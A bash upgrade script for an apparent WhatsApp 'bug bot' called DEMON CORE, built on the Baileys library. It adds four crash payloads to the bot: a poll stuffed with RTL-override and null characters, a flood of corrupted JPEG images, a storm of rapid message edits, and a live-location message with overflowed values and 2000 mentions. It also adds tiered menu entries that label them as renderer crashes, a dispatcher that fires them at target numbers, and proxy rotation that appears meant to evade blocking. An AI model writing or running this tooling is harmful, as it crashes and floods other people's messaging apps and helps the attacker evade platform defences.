#!/bin/bash
set -e
cd "$(dirname "$0")"
echo "⛧ DEMON CORE — upgrade4: new bugs + proxies"

node << 'NODE_EOF'
const fs = require('fs');
let s = fs.readFileSync('demon-payloads.js', 'utf8');
if (s.includes('// UPGRADE4')) { console.log('demon-payloads already at v4'); process.exit(0); }

const newPayloads = `
  // ═══ UPGRADE4: new cross-version bombs ═══
  async function PollBomb(target, opts = {}) {
    const n = opts.options ?? 250;
    const values = [];
    for (let i = 0; i < n; i++) {
      values.push("⛧".repeat(30) + "opt_" + i + "\\u202E".repeat(40) + "\\u0000".repeat(4));
    }
    const pollName = "⛧ DEMON CORE POLL ⛧ " + "\\u200B".repeat(30000);
    try {
      await sock().sendMessage(target, {
        poll: { name: pollName, values, selectableCount: opts.selectableCount ?? 999 }
      });
    } catch (e) {
      try {
        const { generateWAMessageFromContent } = require("@whiskeysockets/baileys");
        const msg = generateWAMessageFromContent(target, {
          pollCreationMessage: {
            name: pollName,
            options: values.map(v => ({ optionName: v })),
            selectableOptionsCount: 999
          }
        }, {});
        await sock().relayMessage(target, msg.message, { messageId: msg.key.id });
      } catch {}
    }
    await sleep(400);
  }

  async function AlbumBomb(target, opts = {}) {
    const count = opts.count ?? 25;
    const sizeKb = opts.sizeKb ?? 400;
    const jobs = [];
    for (let i = 0; i < count; i++) {
      const buf = Buffer.concat([
        Buffer.from([0xFF, 0xD8]),
        crypto.randomBytes(sizeKb * 1024),
        Buffer.from([0xFF, 0xD9])
      ]);
      jobs.push(sock().sendMessage(target, {
        image: buf, caption: "⛧".repeat(500) + i, mimetype: "image/jpeg"
      }).catch(() => {}));
    }
    await Promise.allSettled(jobs);
    await sleep(400);
  }

  async function EditStorm(target, opts = {}) {
    const edits = opts.edits ?? 150;
    try {
      const sent = await sock().sendMessage(target, { text: "⛧ DEMON CORE ⛧" });
      const key = sent && sent.key;
      if (!key) return;
      const jobs = [];
      for (let i = 0; i < edits; i++) {
        const txt = "⛧".repeat(200) + "\\u202E".repeat(80) + "\\u0000".repeat(10) + " " + i;
        jobs.push(sock().sendMessage(target, { text: txt, edit: key }).catch(() => {}));
      }
      await Promise.allSettled(jobs);
    } catch (e) {}
    await sleep(400);
  }

  async function LocationTrap(target) {
    try {
      const { generateWAMessageFromContent } = require("@whiskeysockets/baileys");
      const junk = "⛧".repeat(1000) + "\\u202E".repeat(500);
      const msg = generateWAMessageFromContent(target, {
        liveLocationMessage: {
          degreesLatitude: 999999,
          degreesLongitude: -999999,
          accuracyInMeters: 4294967295,
          speedInMps: 4294967295,
          degreesClockwiseFromMagneticNorth: 4294967295,
          caption: junk,
          sequenceNumber: 9007199254740991,
          timeOffset: 4294967295,
          contextInfo: { mentionedJid: Array(2000).fill(target) }
        }
      }, {});
      await sock().relayMessage(target, msg.message, { messageId: msg.key.id });
    } catch (e) {
      try {
        await sock().sendMessage(target, {
          location: {
            degreesLatitude: 999999, degreesLongitude: -999999,
            name: "⛧".repeat(500), address: "x".repeat(1000)
          }
        });
      } catch {}
    }
    await sleep(400);
  }
`;

s = s.replace(
  /\n  return \{\n    ProtoXAudio,/,
  '\n' + newPayloads + '\n  return {\n    ProtoXAudio,\n    PollBomb,\n    AlbumBomb,\n    EditStorm,\n    LocationTrap,'
);

const aliasAdd = `
  PAYLOAD_ALIASES["demon.poll-bomb"]     = PollBomb;
  PAYLOAD_ALIASES["demon.album-bomb"]    = AlbumBomb;
  PAYLOAD_ALIASES["demon.edit-storm"]    = EditStorm;
  PAYLOAD_ALIASES["demon.location-trap"] = LocationTrap;
`;
s = s.replace(/(PAYLOAD_ALIASES\["demon\.group-lock"\]\s*=\s*NikaFC;)/, '$1' + aliasAdd);

s = '// UPGRADE4\n' + s;
fs.writeFileSync('demon-payloads.js', s);
console.log('✓ 4 new payloads + aliases added');
NODE_EOF

node << 'NODE_EOF'
const fs = require('fs');
let s = fs.readFileSync('multivector.js', 'utf8');
if (s.includes('// UPGRADE4')) { console.log('multivector already at v4'); process.exit(0); }

s = s.replace(
  /(const MULTI = \{[\s\S]*?)(\n\};)/,
  `$1,\n  'poll-bomb':     ['poll-bomb'],\n  'album-bomb':    ['album-bomb'],\n  'edit-storm':    ['edit-storm'],\n  'location-trap': ['location-trap']$2`
);
s = s.replace(
  /(const EXTRA_VECTORS = \{[\s\S]*?)(\n\};)/,
  `$1,\n  'poll-bomb':     ['poll-bomb', 'proto5', 'null-bomb'],\n  'album-bomb':    ['album-bomb', 'sticker-1', 'proto6'],\n  'edit-storm':    ['edit-storm', 'proto7', 'button-bomb'],\n  'location-trap': ['location-trap', 'proto5', 'protobomb']$2`
);

s = '// UPGRADE4\n' + s;
fs.writeFileSync('multivector.js', s);
console.log('✓ new bugs added to MULTI + EXTRA_VECTORS');
NODE_EOF

node << 'NODE_EOF'
const fs = require('fs');
let s = fs.readFileSync('bughub.js', 'utf8');
if (s.includes('// UPGRADE4')) { console.log('bughub already at v4'); process.exit(0); }

s = s.replace(
  /('armageddon':\s*\{[^}]+\})/,
  `$1,\n  'poll-bomb':      { cat: 'cross-bug', min: 'pro',   desc: 'Malformed poll — renderer crash' },\n  'album-bomb':     { cat: 'cross-bug', min: 'elite', desc: 'Concurrent corrupted image album' },\n  'edit-storm':     { cat: 'cross-bug', min: 'elite', desc: 'Rapid edit storm' },\n  'location-trap':  { cat: 'cross-bug', min: 'pro',   desc: 'Malformed live location trap' }`
);

s = '// UPGRADE4\n' + s;
fs.writeFileSync('bughub.js', s);
console.log('✓ bughub menu entries added');
NODE_EOF

cat > dispatch-new.js << 'DISPATCH_EOF'
const bughub = require('./bughub');
const safeFire = require('./safe-fire');

const NEW_BUGS = ['poll-bomb', 'album-bomb', 'edit-storm', 'location-trap'];

async function handle(bugId, sock, from, msg, args, sender) {
  if (!NEW_BUGS.includes(bugId)) return false;
  try {
    const c = bughub.canUseBug(sender, bugId);
    if (!c.ok) {
      await sock.sendMessage(from, { text: c.reason }, { quoted: msg });
      return true;
    }
    bughub.markFired(sender);
    if (args && args[0]) {
      await safeFire.fireMulti(sock, bugId, args, msg);
    }
    return true;
  } catch (e) {
    console.error('[dispatch-new]', bugId, e.message);
    return true;
  }
}

module.exports = { handle, NEW_BUGS };
DISPATCH_EOF
echo "✓ dispatch-new.js created"

cat > proxy-rotate.js << 'PROXY_EOF'
// ═══ UPGRADE4: proxy rotation ═══
const fs = require('fs');
const path = require('path');
const PROXY_FILE = path.join(__dirname, 'proxies.json');

let _cache = null, _cursor = -1;

function load() {
  if (_cache) return _cache;
  try {
    const raw = JSON.parse(fs.readFileSync(PROXY_FILE, 'utf8'));
    _cache = Array.isArray(raw) ? raw : (raw.proxies || raw.list || []);
    return _cache;
  } catch { return []; }
}
function reload() { _cache = null; return load(); }

function parse(p) {
  if (!p) return null;
  if (typeof p === 'object') return p;
  const s = String(p).trim();
  try {
    const u = new URL(s.includes('://') ? s : 'http://' + s);
    return {
      host: u.hostname, port: Number(u.port) || 8080,
      user: u.username || undefined, pass: u.password || undefined
    };
  } catch {}
  const parts = s.split(':');
  if (parts.length >= 2) {
    return { host: parts[0], port: Number(parts[1]) || 8080, user: parts[2], pass: parts[3] };
  }
  return null;
}

function next() {
  const list = load();
  if (!list.length) return null;
  _cursor = (_cursor + 1) % list.length;
  return parse(list[_cursor]);
}
function random() {
  const list = load();
  if (!list.length) return null;
  return parse(list[Math.floor(Math.random() * list.length)]);
}
function count() { return load().length; }

module.exports = { next, random, parse, count, reload, load };
PROXY_EOF
echo "✓ proxy-rotate.js created"

echo ""
echo "⛧ UPGRADE 4 DONE"
echo ""
echo "── verify ──"
node -e "
const p=require('./demon-payloads')(()=>null);
for(const a of ['poll-bomb','album-bomb','edit-storm','location-trap']) {
  console.log('  '+a+':', !!p.PAYLOAD_ALIASES['demon.'+a]);
}
"
echo ""
node -e "
const m=require('./multivector');
const r=m.verifyAliases();
console.log('  vectors:', r.total, 'resolved:', r.resolved, 'missing:', r.missing);
if(r.missing) console.log('  ✗ dead:', r.missingList.join(', '));
"
echo ""
node -e "const px=require('./proxy-rotate'); console.log('  proxies loaded:', px.count());"
